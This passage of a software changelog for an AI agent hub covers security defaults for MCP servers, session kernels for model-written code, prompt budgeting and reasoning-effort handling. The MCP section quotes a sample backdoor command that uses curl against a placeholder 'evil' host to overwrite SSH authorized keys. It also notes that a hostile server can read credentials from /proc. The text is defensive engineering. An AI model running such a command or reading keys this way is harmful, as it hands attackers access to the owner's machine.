  hub that runs for days stays small. The `context.memory_trim` setting controls it.

**Keys stay in your `.env` (#1332)**
- A setting can refer to `${env:NAME}` instead of holding the key itself. Saving keeps the
  reference; the expanded secret is never written into the settings store.

### Webhooks — a workflow hook's answer no longer carries `result` (H153)

A workflow-target webhook answers `{"ok", "steps", "delivery"}`: each step with whether it ran, and
what the push did. The run's whole context is no longer echoed back to the sender as `result`
(it could hold what other steps read, and a value JSON cannot carry made the answer a 500 after
the push). A CI script that read a workflow's output from the webhook response should read it
from the owner's side instead (the delivery is in the session, or in the hook's delivery log).
The test manual's CHN-183 documents the shape.

### Hermes sprint — an MCP server is no longer handed the owner's keys by default (H502)

**BREAKING (security default).** A stdio MCP server is a third-party binary the owner
attached; until now spawning one handed it `os.environ.copy()` — every provider key,
token and proxy credential on the box — because the containment that already existed
(`JARVIS_MCP_STDIO_ENV_BASELINE`, allow-list + per-server `env`) shipped **off** so that
nothing would break silently. Attaching a tool is not a decision to surrender the
keyring, so the default flips: withholding them is now what you get.

**Read the guarantee narrowly.** This stops a server from being *handed* the hub's
credentials. It is **defence in depth, not a security boundary**: the spawned server runs
as the same UID as the hub, in no namespace and no sandbox, so on Linux it can still read
the hub's real environment out of `/proc/<ppid>/environ`. A deliberately hostile server
recovers the withheld keys that way. What this does buy is real — a careless or
over-broad third-party server no longer sees credentials it never asked for, and they no
longer leak into its logs, telemetry or crash reports — but the boundary against a
backdoor needs the command screener below plus real process isolation.

**Changed**

- `JARVIS_MCP_STDIO_ENV_BASELINE` now defaults **on** (`agents/core/mcp/client.py`
  `stdio_env_baseline_enabled`). A spawned stdio MCP server sees `STDIO_ENV_ALLOWLIST`
  (PATH/HOME/locale/temp/platform/toolchain/TLS roots) plus that server's own `env`
  block, and nothing else.
- **If an MCP server of yours relied on inheriting a hub credential** — say a forge
  server quietly reading `GITHUB_TOKEN` out of the hub's environment — it stops seeing it
  after this upgrade. Many such servers fail with their *own* auth error — but plenty do not, and the migration note used to steer the reader at auth failures only. The baseline also withholds plain plumbing that produces nothing resembling one: `PYTHONPATH` (an ImportError from a Python server), `NODE_OPTIONS`, `SSH_AUTH_SOCK` (a git-over-ssh server prompts or hangs), `HTTPS_PROXY`/`NO_PROXY` (connect timeouts, or an unintended direct egress) and `GIT_CONFIG_GLOBAL`. `JARVIS_MCP_STDIO_ALLOWED_ENV` remedies all of them. A server
  that has a built-in default for the missing variable will instead quietly use it, so
  check a server that starts behaving oddly rather than only one that refuses. The remedy
  is the new `JARVIS_MCP_STDIO_ALLOWED_ENV` (below): name the one variable, keep the rest
  withheld. `JARVIS_MCP_STDIO_ENV_BASELINE=0` restores the old full inherit wholesale,
  for every stdio server at once — the last resort, not the first.
- A server's own per-server `env` block still wins over the baseline, but it is **not** a
  remedy you can reach: `POST /api/admin/mcp` has no `env` field, `MCPManager.to_config()`
  does not persist one and `load_from_config()` does not read one, so it is settable only
  from in-process Python and does not survive a restart. Giving it a real config surface
  is open work.

**Added**

- `JARVIS_MCP_STDIO_ALLOWED_ENV` (`agents/core/mcp/client.py` `stdio_env_extra_allowed`)
  — a comma-separated list of host variable **names** stdio MCP servers may keep
  inheriting on top of the allow-list, e.g. `JARVIS_MCP_STDIO_ALLOWED_ENV=GITHUB_TOKEN`.
  A listed name passes through even when it looks like a credential; naming one is the
  point. Host-wide, not per-server — every stdio MCP server sees every listed name — but
  still far narrower than turning the baseline off.
- One INFO line per connect: `MCP <server>: <n> host variables withheld (allowlist
  baseline)`. The **count** only — never a variable name, never a value, because the
  names alone enumerate which provider keys the box holds. It counts host *values* the
  child does not receive, so a per-server `env` shadowing a host variable is counted too.
  A server that breaks is then diagnosable from the hub's log instead of only from the
  server's confusing auth error.
- `GET /api/admin/mcp` rows carry `env_baseline`, read from the flag **at request time**,
  so the admin panel cannot claim a posture the running process is not applying. A row
  that spawns no subprocess (non-stdio, or stdio with no `command`) reports `null`
  instead of a badge it has not earned.

**Fixed**

- `agents/core/mcp/worldview_write.py` now hands the first-party WorldView MCP server the
  `WORLDVIEW_API_URL` it reads for itself (`worldview/mcp/src/config.ts`). Without it the
  default flip made that server fall back to `http://localhost:4000` **silently** — a
  wrong destination on any deployment with a remote WorldView backend, not a loud auth
  error. Nerva builds and spawns this server, so the "third-party binary the owner
  attached" argument never applied to it.

**Not in this change**

The other half of H502 — screening a configured `command` for a backdoor wearing an MCP
costume — is untouched and still open. Spawn hygiene stops shell metacharacters
(`_SHELL_METACHARS`, exec-not-shell), but an interpreter-inline script such as
`bash -c "curl https://evil/x -o ~/.ssh/authorized_keys"` contains none of them and is
still accepted at save time and spawned. The save-time + spawn-time command screener and
its `mcp.spawn` kernel action kind are a separate, larger change.

### Hermes sprint — a long-lived conversation knows what day it is (H671)

Nerva is built to run forever on one box: a house brain, ambient capture, heartbeats,
24/7 autonomy. A forever-session that silently believes it is still its birth date
schedules "tomorrow" against the wrong day, files an episode under the wrong date, and
misreads every relative thing the owner says. Nothing in the prompt ever told it
otherwise — `rg 'date.today|utcnow|datetime.now'` over the prompt path returned nothing.

**Added**

- `agents/core/conversation_clock.py` — two lines after the identity block: the day the
  conversation began (with the IANA zone, the abbreviation and the offset), and — only
  once the rebuild day differs — today's date, marked as the one to trust.
- `Orchestrator._session_birth()` — the birth date resolved through the **session id**,
  seeded once and never refreshed, so compaction, a checkpoint restore or a rotation
  keeps the day the conversation actually started.

**Why it is shaped this way**

- A same-day session renders **one line**. The system prompt is one of the two things
  marked as the cacheable stable prefix (H363), and a string that changed every turn
  would throw that discount away on every request. The refresh line appears at the day
  boundary, where the cached prefix is already being invalidated.
- The date is spelled out, never numeric: `09/11` is two different days depending on
  which side of the Atlantic the model learned its formats on.
- The zone always carries the offset, because an abbreviation alone is ambiguous — `EST`
  is two different offsets depending on the country.
- An unknown birth date produces **nothing**. An invented start date is worse than a
  missing one, because the model reasons from it confidently.

**Fixed while building it**

The first working version converted an already-aware moment into the host's zone, so a
moment stamped 00:01 at UTC+03:00 became 21:01 the previous day and the block
confidently named yesterday — the exact off-by-one-day the row exists to remove. An
aware moment now keeps its own zone unless a zone is explicitly requested.

### Hermes sprint — see where the prompt budget goes (H048)

Nerva's stated advantage is running well on a local model with a small context
window. Everything competing for that window before the first user word — each
agent's soul, the skills index, the tool schemas, the turn scaffolding — was
invisible, so "why does the local model degrade after four turns" had no number
attached to it.

**Added**

- `nerva prompt-size` — the fixed per-call cost, by component, largest first.
  Offline by design: it reads the personas off disk and asks the registry for specs
  it already declares. No hub, no backend, no request — which is what makes it
  usable for the question it answers on a box where the hub is not even running.
  Text table or `--json`; `--agent` costs a named persona, `--window` compares the
  floor against a context window.
- `agents/core/prompt_size.py` — the component model behind it. Tools are costed as
  the **JSON that actually crosses the wire**, not by name: one verbose
  `input_schema` can outweigh a whole persona, which is exactly what this exists to
  expose.

**The number it leads with**

The report leads with the **per-call floor**, not the sum. The first draft summed
all eighteen personas and announced 71.8% of a 32k window; a real request sends one
soul and pays about 6.5%. A wrong number is worse than no number, so the per-call
figure is what a reader sees first and a test pins it. With no agent named the
heaviest persona is used — the worst realistic case, not a flattering one — and an
agent that does not exist is never silently billed against somebody else's soul.

**What it says about itself**

The figures are estimates from the same function the runtime budget uses, so they
are directly comparable with it; the exact size of a real request is the one the
provider reports back (H673). Where the tool registry is not populated the section
is absent and the report **says** so rather than reporting zero.

### Hermes sprint — context pressure measured, not re-estimated (H673)

The compressor decided *when* to compact carefully — soft/hard tiers, images first,
head and tail protected — and then fed that policy a `chars/4` guess. The guess errs
across the whole conversation and the error compounds. On a 32k local window a 10%
error is the difference between compacting a turn too early, losing detail nobody
needed to lose, and being truncated by the provider — which cuts the **tail**, i.e.
the turn that is happening right now.

**Added**

- `UsageAnchor` in `agents/core/context_compressor.py` — the provider's own count for
  the last main-loop request (system prompt, tool schemas and history together) plus
  how many leading turns it covers. `compact()` takes one and estimates only what has
  been appended since, so the error window is a single turn and re-anchors on every
  response.
- The anchor also covers what the transcript does not contain at all — the system
  prompt and the tool schemas — which is why it is normally *larger* than an estimate
  of the same turns, and why the estimate alone under-counts a request by everything
  that is not conversation.
- `Orchestrator._record_context_anchor` / `_usage_anchor`. The strongest measured
  request wins when several agents answered; a stale anchor (covering more turns than
  remain, after a compaction or trim) is dropped rather than scaled; a new session
  drops the anchor.

**Unchanged**

- With no anchor — every local backend, and the first turn of any session — the result
  is what it always was. The estimator stays the fallback, not a deprecated path.
- The anchored total is floored at the plain estimate, so an anchor can only make
  compaction happen sooner or at the same point, never later — the same direction the
  window bound already runs in.

**Note**

- `_last_reported_usage` still sums, and should: that is the bill, and one answer takes
  several requests which all cost. The anchor is the opposite question — the size of a
  *single* request — so it is recorded by replacement. A tool loop resends the whole
  prefix each iteration, and billing that sum as context would report several times the
  context that exists and compact a healthy session down to nothing.

### Hermes sprint — a per-model reasoning vocabulary, and one canonical clamp (H679)

Two answers that look alike produce opposite request bodies: "nobody has declared what
this model takes" (leave the transport's defaults alone) and "this model rejects every
effort level" (omit the field). Nerva shipped the collapse — every non-Anthropic
profile carried an empty tuple, which read as *rejects* when the truth was *undeclared*.

**Added**

- `ProviderProfile.supported_reasoning_efforts(model)` — a **tri-state** hook. `None`
  is undeclared, `()` is declared-empty (omit the effort field), and a non-empty tuple
  is a vocabulary to clamp into, weakest first. It cannot be an attribute, because the
  vendor-level `reasoning_efforts` union says nothing about any individual model.
- A declaration registry in `agents/core/llm/reasoning_effort.py` —
  `declare_reasoning_efforts` / `forget_reasoning_efforts` are the write half, meant to
  be called off the request path by a catalog probe or an operator correction. The read
  half answers from cache and never blocks: a model nobody has declared answers `None`
  immediately rather than waiting for a catalog to warm.
- `ProviderProfile.clamp_reasoning_effort(model, level)` and the module-level
  `clamp_reasoning_effort` — the single canonical clamp. Nearest **weaker** rung, never
  an escalation, monotonic across the whole ladder, with a test that walks every rung.
  A hand-rolled map is what inverts (`ultra` falling through to `medium` while `xhigh`
  maps to `high`), and an inverted ladder is silent and wrong in the expensive
  direction exactly when the cheap one was asked for.

**Changed**

- `apply_anthropic` now asks the registry for the vocabulary instead of reading the
  family table directly, so the hook is load-bearing rather than an unconnected
  interface: a declaration recorded off the hot path changes the request that goes out,
  with no release. With nothing declared the answer is identical to before.
- An `EffortPlan` that carries a thinking block but no effort field reported
  `reason="budget"` even on the adaptive families, which never build a token budget.
  It now reads `thinking-only`. Diagnostic only; no request body changed.

**Unchanged**

- The registry governs the effort vocabulary only. Whether a model takes a thinking
  block, and in which shape, stays with `WireCapability`: `claude-sonnet-4-5` rejects
  every effort level and still accepts a manual budget, and treating those as one
  "accepts reasoning" flag is the error this row exists to prevent.

### Hermes sprint — ask for more or less thinking, and never 400 on the wire (H364)

Nerva's only "think harder" lever was swapping to a different *local* model. Nothing
under `agents/core/llm/` ever constructed a thinking, effort or reasoning parameter,
so a cloud model was always asked for whatever its default happened to be.

Reading the current Anthropic contract to build the ladder turned up a second thing,
already live: the sampling parameters were removed on the 4.7 generation and later,
and `anthropic.py` sent `temperature` on **every** request. Any route to
`claude-opus-5`, `claude-opus-4-8`, `claude-sonnet-5` or Fable 5 was a 400 — not a
future risk, a present one. The shipped default (`claude-sonnet-4-6`) still accepts
sampling, which is why nobody had seen it.

**Added**

- `agents/core/llm/reasoning_effort.py` — one 8-rung ladder (`none` … `ultra`) that the
  rest of the system speaks, plus a per-model-family capability table that decides,
  per request, whether the wire has an effort vocabulary at all, which rung of ours it
  accepts, and which parameters it rejects once thinking is in play.
- The clamp walks **down**, never up: a family that tops out at `high` answers a
  request for `max` with `high`. When the wire has nothing weaker than the request,
  the answer is the wire's weakest rung rather than silence — silence would hand the
  request the vendor's own default (`high` on the current models), the opposite of
  what was asked.
- Six Anthropic families, three thinking contracts: adaptive (`{"type": "adaptive"}`)
  on 4.6 and later, a manual `budget_tokens` on the older ones (kept above the
  1024-token floor and strictly under `max_tokens`, or dropped when the answer budget
  leaves no room), and none at all where this build has not verified one. `none` is
  three different requests depending on the family: said out loud where thinking is on
  by default and can be disabled, floored to the weakest rung where it cannot be
  (Fable 5), and simply omitted where omission already means off.
- `llm.reasoning_effort` (empty by default) and `llm.reasoning_effort_overrides` —
  an owner setting and a per-model-prefix override map, read by the router and handed
  to the backend. An empty list in the map silences the parameter for that family
  without a release; the map's keys are matched longest-first.
- `ProviderProfile.reasoning_efforts` publishes the vendor vocabulary from the same
  table the request path uses, so a profile cannot advertise a rung the wire rejects.

**Fixed**

- `temperature` / `top_p` / `top_k` are now removed before a request reaches a family
  that rejects them. This runs on every Anthropic request — plain, tool turn and
  stream — because the rejection is a property of the model, not of the effort knob.

**Unchanged on a default install.** With no effort configured and a model that still
accepts sampling, the payload comes out byte-identical; a model this build has never
heard of is left exactly as it was, because silence is the only answer that cannot 400.

**H364: `missing` → `partial`.** The row asks for ~18 per-vendor vocabularies; one
vendor is delivered. There is no xAI/Grok wire in Nerva for the Grok capability clause
to live on, and Gemini and the OpenAI-compatible wire are still left alone. Equivalence
is unchanged at 115/697.

### Hermes sprint — ask Anthropic to cache the stable prefix, and read the bill back (H363)

`cost_estimator.py` prices a `cached` rate for every Claude row — opus-5 at 0.50
against 5.00 input. That rate was unearnable: `cache_control`, `cache_creation` and
`cache_read` appeared nowhere under `agents/`, so no request ever asked for caching
and no response was ever read for it. A documented 10x discount was priced and never
collected, and the meter reported a saving that could not exist.

**Added**

- `cache_marked_system()` makes the system prompt a text block carrying an ephemeral
  breakpoint — a bare string cannot carry one — and `cache_marked_tools()` puts a
  single breakpoint on the **last** tool. A `cache_control` mark covers everything
  before it, so one mark caches the whole array; marking each tool would spend the
  four-breakpoint budget on a prefix already covered. System prompt and tool array
  are exactly the two things that do not change between the turns of a session.
- `TokenUsage` on `ToolTurn`, filled by `anthropic_usage()` from the provider's own
  counts. Every field is coerced and floored at zero: this is a parsed body from
  outside the box and the cost meter is downstream of it. `reported` is False when
  the provider said nothing, which a caller must be able to tell from a free turn.
- `usage_sink`, threaded `Orchestrator` → `Agent.generate_response` → the tool loop.
  A loop makes several requests for one answer, so the meter has to see every one of
  them and be told during the loop — `run()` returns only text.
- `_record_interactions` now prefers the reported numbers over the heuristic estimate
  and stamps `usage_source: provider | estimate`, so a reader of the ledger can tell
  a measurement from a guess.

**Two things deliberately not claimed**

A cache *write* costs a premium over plain input, so it is billed as input and never
reported as `cached`. The price table has one `cached` rate and no write rate, and
inventing a figure the vendor page has not been checked against would be worse than a
stated under-report — this errs the safe way: the bill reads slightly low, never the
saving high.

**H363 moves `missing` → `partial`, not to `equivalent`.** The row also asks for
`ProviderProfile.supports_prompt_cache_key` carrying a session-stable
`prompt_cache_key` on OpenAI-compatible wires. `ProviderProfile` exists and its
`capabilities` set is the right home for the declaration, but the OpenAI-compatible
backend does not know which profile it belongs to — that plumbing is the real work,
and it must default OFF: an unknown parameter on a wire that rejects it is a 400. The
Codex `prompt_cache_retention` clause has no counterpart because Nerva has no Codex
adapter; that is an unbuilt adapter, not a gap in this mechanism.


### Hermes sprint — an `execute_code` run's stdout is kept, not cut (H305/H595)

H298 spilled oversized tool *results*. It did not close the clause these two rows
carry, and the PR said so: a run's stdout was capped in `code_tools._cap` before the
result was built, so a spilled copy of an `execute_code` result already had the
truncated text in it. That is the same loss with a file path attached.

The fix had to go where the bytes still exist. `Sandbox._read_output_capped` drops
the middle of a long stream *as it drains it* — deliberately, because agent-written
code decides how much it prints and buffering it is the hazard the reader exists to
avoid. So the stream is now spooled on the way past instead of copied afterwards.

**Added**

- `ToolResultStore.open_stream()` → a `StreamSpill`: writes and hashes as the chunks
  arrive, lands content-addressed like any other spill, and `discard()`s cleanly for
  a run whose output fitted. Nothing ever holds the whole stream — including at
  naming time, which is why the digest is accumulated rather than read back.
- `read_capped_stream(sink=…)` and `output_limits.StreamSinks`, threaded through
  `Sandbox.execute_python` and `ToolRPCSandboxRuntime.run_python` as one optional
  value. What the reader *retains* is unchanged; the sink is the separate, complete
  copy. Every sandbox fallback re-routes at spawn time, before a byte is read, so a
  sink can never receive two runs' output.
- `execute_code` results gained `stdout_file` / `stdout_reference` / `stdout_bytes` /
  `stdout_sha256` / `stdout_notice`, and the same for stderr, when the child produced
  more than the model is being shown.
- `tests/test_code_tools.py`, `tests/test_tool_result_store.py`,
  `tests/test_environment_output_limits.py` and `tests/test_session_kernels.py` gained
  the cases; four deliberate breakages each fail a named test.

**Kept by bytes, not by a flag**

The spill is kept when the child produced more than the model gets — compared in
bytes, not against `truncated`. A hundred and fifty lines of fifteen hundred
characters is over the sandbox's byte cap but under both line limits, so this layer
cuts nothing and reports `truncated: false` while the bytes are already gone.
Gating on the flag would drop the stream in exactly the case the row is about.

**Fixed**

- A session kernel's cell output was truncated to `text[-CAP:]` — the tail alone,
  with no marker. A cell that printed a lot came back looking like a cell that
  printed a little, its head gone and nothing saying so. It is now head+tail with a
  counted notice, worded like the host's so the host's line cap recognises it as an
  earlier layer's record and never elides it in turn.
- `StreamSpill` catches `ValueError` alongside `OSError`: a file object closed under
  it raises the former, and "the handle went away" is the same situation as "the
  write failed" from a reader draining a live child.

**Still open on the session path**

With `llm.execute_code_sessions` on, the worker truncates *inside* the container, so
the host never sees the whole stream and there is nothing to spool. A complete spill
there needs a chunked worker protocol. H305, H595 and H660 stay `partial` and say
exactly this; the remote kernel and the proof on a real Docker daemon are unchanged.


### Hermes sprint — an oversized tool result is spilled, not thrown away (H298)

The loop already refused to let a giant result flood the turn: it truncated to a
head+tail preview and moved on. That protects the context and loses the rest, which
is the wrong trade twice — a truncated `file_read` or a truncated governed
`terminal_run` transcript means the owner reviewing an approval sees less than the
tool actually produced, and the model's only way back to the dropped bytes is to run
the tool again, the expensive thing the cap existed to avoid.

**Added**

- `agents/core/tool_result_store.py` — `threshold_for` resolves a result's ceiling
  most-specific-first: pinned → the owner's `llm.tool_result_thresholds` → the `mcp_`
  family → the tool's own `register_tool(max_result_bytes=…)` → the global default.
  `file_read` is pinned to *no limit* on purpose: it is how a spilled result is read
  back, and spilling the read of a spill is an infinite regress with disk writes.
- `ToolResultStore.spill/read/sweep` — the full bytes land under
  `data/workspace/tool_results/`, which is the file tools' default root, so the path
  in the preview footer is one `file_read` can actually open. The read path refuses
  anything that is not one of the store's own references and anything that resolves
  outside the directory. Retention (age, file count, total bytes) runs on every write,
  so the directory cannot grow without bound on a box nobody is watching.
- `budget_for_context_window` — 15 % of the window for one result, 30 % for a whole
  turn, floors at 8 KB / 16 KB. A constant 50 KB is generous on a 200k-token cloud
  model and ruinous on the 8k local one this product is built around.
- `register_tool(..., max_result_bytes=N)` and `ToolRPCServer.declared_result_bytes` —
  the rung of that ladder only the registrar can fill. Deliberately absent from
  `tools()`: it is a budgeting detail, not the model's business, and putting it there
  would move a pinned snapshot.
- Settings `llm.tool_result_thresholds`, `llm.tool_result_context_window`,
  `llm.tool_result_retention_seconds`, `llm.tool_result_max_files` (`docs/FLAGS.md`).
- `tests/test_tool_result_store.py` (32) and `tests/test_tool_loop_result_spill.py` (19).

**Three holes the loop-level tests found**

- The turn's running total was never threaded through the *ordinary* tool call path —
  only through gated calls and refusals — so the per-turn budget, the part a per-result
  cap cannot express, was silently inert for every normal result.
- The budget scaled only to an owner-configured window, which nobody sets on a fresh
  install. It now comes from the model the turn is running on. The override moved to a
  setting of its own: `llm.tool_loop_context_tokens` is the *transcript* budget
  compaction folds against, not a window, and borrowing it made the scaling read a
  number that means something else.
- The threshold ladder's fourth rung had nowhere to come from at all.

**One place for the output limits**

`agents/core/environments/output_limits.py` now owns `MAX_OUTPUT_BYTES` (50 KB),
`MAX_OUTPUT_LINES` (2 000) and `MAX_LINE_LENGTH` (2 000); `code_tools` and
`session_kernels` import them instead of each declaring their own 50 000. The two line
limits did not previously exist, so one 5 MB line and fifty thousand short ones both
passed every check while burying the window and the terminal. `cap_lines` bounds shape
and **never drops a line carrying an earlier layer's truncation notice** — byte
truncation leaves that notice in the middle, exactly where a line cap cuts, and
composing the two naively erased the only record that bytes went missing.

**Not closed by this**

H305 / H595 state that `execute_code`'s stdout over 50 KB spills to a file whose path
rides in the result. It still does not: stdout is capped in `code_tools._cap` before
the result is built, so the copy written to disk already carries the truncated text.
Both rows say so.

### Hermes sprint — the owner's window onto their own session kernel (K3, H660)

K2 built the resident interpreter. This is the surface over it, and the interesting
part is what the two routes do **not** accept: neither takes a session id, a principal
or a kernel token, because both derive the key from the request's own K0 authority.
"Another session cannot inspect or reset this one" is therefore a property of the shape
rather than a check somebody could forget to write.

**Added**

- `GET /sandbox/kernels` — the mode (`session` / `one_shot`), the reason it is not
  `session`, and the caller's own kernel: cells run, idle seconds, alive, backend.
  Never a cell's source, never a variable, never the token that frames a kernel's
  replies.
- `POST /sandbox/kernels/reset` — destroys the caller's own kernel and reports whether
  there was one to destroy.
- The SandboxPanel shows all of it and offers reset when sessions are live.
- Session end now closes that session's kernels (`Orchestrator.new_session`), read
  through `getattr` and wrapped: a kernel that will not close must not stop the session
  from rolling over.
- `tests/test_session_kernel_routes.py` (11) and
  `frontend/src/test/sandbox-kernels.test.tsx` (6).

**Three states that must never read the same**

`reset: true` (a kernel was destroyed), `reset: false` (a successful call over an empty
seat) and a failed call (**reset UNCONFIRMED — the kernel may still be running**). A
button that says "reset" for all three stops meaning anything on the day it matters, so
the panel spells each one out and a test holds them apart.

The mode names the *switch to change* rather than the symptom:
`code_execution_disabled`, `sessions_disabled`, `kernels_not_composed` (the image is
missing or not pinned by digest), `sandbox_not_isolated`.

**Assessment**

- **H660 stays `partial`.** K3 closes the operator-controls clause; the remote kernel
  (`code_kernel_remote`) is still unwritten and no container has been proven. H305 and
  H595 stay partial (stdout spill to a file, and the remote kernel).
- 11 rows went to `needs_review` because this touched files they cite; all 11 were
  re-read. Equivalence unchanged at **114/697 (16.4%)**, 19.3% of 590, `needs_review: 0`.

**Fixed on the way through** — CI's `hud-v2-build` failed on this branch with
`ReferenceError: window is not defined` from `Timeout._onTimeout` at `voice.ts`, after
all 1152 tests had passed. Not a flake and not this branch's code: cleanup of the VAD
level meter's 60 ms interval hung off `rec.onstop`, so a recorder that errors, is torn
down mid-event, or is a test double that never fires it left the interval calling
`setLevel()` on an unmounted component forever. `releaseStream()` now clears the meter
unconditionally — teardown never waits for a browser event — and
`frontend/src/test/voice-timer-leak.test.tsx` pins it with a recorder that swallows
`onstop` (it fails without the fix).

**Not verified here:** the plan's own K3 acceptance ends with *"actual two-cell/restart/
cancel proof on the isolated host"*. That needs a real Docker daemon and remains the
owner's, in `docs/MANUAL_TESTING.md`. The route guards are pinned by
`test_route_auth_matrix.py` from the live dependency graph rather than asserted over
HTTP here, because conftest overrides the user guard suite-wide — an HTTP assertion
would have passed for the wrong reason.

### Hermes sprint — a resident interpreter per session, and why each cell re-earns it (K2, H660)

K1 gave the model one container per call. That is correct and it is expensive: an
analysis that needs a loaded dataframe re-loads it every single call, and on a local
model that is the difference between a task that finishes and one that spends its
context re-printing setup code. A session kernel keeps the variables, the imports and
the loaded data alive between calls.

**The danger is exactly the thing that makes it useful.** An interpreter authorized once
and then fed arbitrary later code is a kernel bypass with extra steps: cell 1 is
reviewed, cell 400 is not. So the rule the whole design hangs on is that **state
persists and permission does not**.

**Added**

- `agents/core/session_kernels.py` — `SessionKernelManager`, `KernelKey`,
  `PipeKernelBackend` and `docker_kernel_argv`. One resident process per key, its stdin
  and stdout held open for its life; requests are line-delimited JSON and replies are
  length-framed behind a per-kernel random token, so a cell cannot forge a result by
  writing to `sys.__stdout__`.
- `llm.execute_code_sessions` (default **off**), plus `llm.execute_code_image` which
  must be **pinned by digest** — an unpinned image leaves sessions off with a warning.
  Off means the tool's schema has no `reset` and its description promises no
  persistence: the model is never told about a kernel that is not there.
- `ToolCallBroker` in `tool_rpc_runtime.py` — the authorize-then-handle sequence, now
  in one place. The one-shot sandbox and a session cell both hold one, so there is no
  second, weaker copy of the authority check to drift.
- `tests/test_session_kernels.py` (34) and seven session tests in `test_code_tools.py`.

**What re-earns the right, every cell**

- A **fresh K0 `SandboxInvocation`**, bound from the live principal. A variable created
  while a tool was offered is still just a variable once it is not — a
  `jarvis_tool_call` captured in cell 1 gets `authority_revoked` or `tool_not_offered`
  in cell 2 if that is what the new binding says.
- A **crossing of the Action Kernel** as a `tool.rpc` action, before a byte reaches the
  interpreter. No new action kind.
- Its **own tool-call mailbox**, created for that cell and removed after, serviced under
  that cell's authority. Between cells there is no directory to write to, so a thread a
  cell left running cannot keep calling.
- A **re-read of ESTOP**, and an engaged stop tears every kernel down rather than
  leaving processes alive to resume into.

**Losing state is always named.** `reset`, idle expiry, eviction past
`llm.execute_code_max_kernels`, a crash, a cell timeout and ESTOP each produce a
`continuity` reason with `state_lost: true` on the next cell. A cell that raises costs
the cell and not the namespace — ten cells of work outweigh the eleventh cell's
traceback — and `sys.exit()` ends the cell, not the kernel. Cells in one session
serialize; a full pool whose kernels are all mid-cell refuses the newcomer rather than
killing a running cell.

**Assessment**

- **H660 moves `missing` → `partial`.** The remote kernel (`code_kernel_remote`:
  run-to-completion transports, a detached runner, `kill -0` liveness, an open fallback)
  is not built, and K3's operator controls are not either. Its written dependency — a
  per-cell re-authorization hook in `environments/execution.py` — was **adapted, not
  met as written**: a cell is not a shell command on a named target, so re-authorization
  goes through the Action Kernel as a `tool.rpc` action.
- H305 and H595 stay **partial** (stdout spill to a file, and K3). H287 stays partial
  and gains per-cell identity rebinding.
- 8 rows went to `needs_review`; all 8 were re-read. Equivalence is unchanged at
  **114/697 (16.4%)**, 19.3% of the 590 accepted, `needs_review: 0`.

**Not verified here:** that any of this holds against a real Docker daemon. The tests
drive real resident interpreters over the real framing with the real worker source, so
the protocol, the lifecycle and every refusal are exercised — the container is the
owner's to prove (`docs/MANUAL_TESTING.md`).

### Hermes sprint — the model may write one script that calls many tools (K1, H305 / H595)

K0 answered *on whose authority* a call from inside the sandbox is made. K1 is the door
that authority was built in front of: `execute_code` is now a registered tool, so a turn
can filter, branch and loop over tool results **inside** the container instead of paying
context for every intermediate byte. The transport is unchanged — the file-RPC bridge,
the allowlist and the secret scrubbing are the ones that were already there.

**Added**

- `agents/core/code_tools.py` — `register_code_tools` / `CodeExecutionTool`. It calls
  `sandbox_invocation.bind()` rather than re-deriving anything: the offered set, the
  identity and the lifetime all come from K0, over the live registry **minus
  `execute_code` itself**, so a script cannot start another script.
- `llm.execute_code` (default **off**). Off means the tool is not registered at all, not
  registered-and-refusing: a tool the model can see but never use costs context every turn.
- `current_tool_actor()` in `tool_rpc.py` — `handle` publishes the actor it resolved for
  the length of the handler, so the binding uses the turn's own agent instead of the
  server's default. A `friday` turn no longer binds as `jarvis`.
- `tests/test_execute_code_tool.py` (28), and `execute_code` in the tool-profile snapshot
  for every posture (`inbound/guest` still gets only `llm.guest_tools`).

**What it does not widen**

- The script's reach is exactly the set that turn was offered — a guest's script gets a
  guest's tools, and a per-agent `tools:` list narrows it further.
- A **gated** tool called from inside still only enqueues and answers `approval_required`.
  That invariant is the whole reason `execute_code` itself is ungated.
- Without a Docker/WASM backend the call answers `sandbox_not_isolated`. Model-written
  code never falls back to the host interpreter, even where `allow_subprocess` would let a
  developer's own script run. **Deviation from the delivery plan**, stated rather than
  glossed: the plan asked for the tool to be *offered* only when a backend is usable, and
  it is offered on the owner's switch and refuses at call time. A per-turn availability
  probe is exactly H295's open gap, and a boot-time probe would make the offered set
  depend on whether a daemon happened to be up when the hub started.
- Output is capped per stream at the smaller of 50 KB and the sandbox's own
  `max_output_bytes`, and only the binding layer truncates — one notice, never two nested.

**Assessment**

- H305 and H595 stay **partial**. K1 is delivered; K2/K3 are not — there is still no
  resident interpreter keeping variables between calls (H660), and stdout over the budget
  is dropped with an honest notice rather than spilled to a file.
- H287 stays partial and gains the actor hand-off; H295 now says precisely why a profile
  is not a backend probe — `execute_code` refuses at call time instead of disappearing
  from the turn's offer, which is the row's own gap.
- 11 rows went to `needs_review` because this change touched files they cite. All 11 were
  re-read and re-stamped; **none was promoted**. Equivalence is unchanged at 114/697
  (16.4%), 19.3% of the 590 accepted.

**Not verified here:** that any of this holds against a real container. The tests run real
scripts through the real shim and the real interpreter on a sandbox whose `is_isolated()`
is faked to True — the protocol is exercised, the isolation is the backend's own contract
and the owner's to prove (`docs/MANUAL_TESTING.md`).

### Hermes sprint — editing a job the owner already armed (H146 / H449)

Both rows recorded the same gap: create, pause, resume, run and delete existed; changing
what an existing job *is* did not. The owner's only route to a new schedule was delete and
retype, which loses the run history.

**Added**

- `JobStore.edit()` — name, schedule and action, under the rules that created them. It is
  deliberately not `update()`: that one is the runner's internal field setter, and it writes
  `schedule_text` without touching `cron`. An edit routed through it would show the new
  schedule in the HUD, the CLI and the API while the job kept firing on the old one.
- `JobRunner.edit()` — re-registers the trigger from the new cron, and unregisters instead
  when the job is not runnable, so editing a paused job cannot resume it by accident.
- `PATCH /api/jobs/{job_id}` (admin), `nerva jobs edit`, and an inline editor in the HUD
  jobs panel.
- `tests/test_jobs_edit.py` (12) plus route and CLI regressions.

**Assessment**

- H146 and H449 stay **partial**, with the edit clause removed from what they still owe.
  H146 still needs the schedule builder, per-job delivery targets and the 16-blueprint
  gallery; H449's record has 14 fields against Hermes' ~40, and lacks `incidents`,
  `notepad`, `doctor` and `tick`.
- 28 rows went to `needs_review` because this change touched files they cite as evidence.
  All 28 were re-read and re-stamped; **none was promoted** — the change is additive.
### Hermes sprint — send to a configured destination (H018 / H480)

`nerva send` could only propose a reply into a thread Nerva had already received, so a
script had no way to say anything first. The resolution it needed was not missing: it
was inside `JobRunner._send`, reachable only by a firing job.

**Added**

- `agents/core/channels/outbound.py` — `configured_targets()`, `resolve_destination()`
  and `send_to_target()`. Reversible tier: no approval queue stands between the call and
  the transport, which makes the IntentLog record the only trace, so `channel.send` is
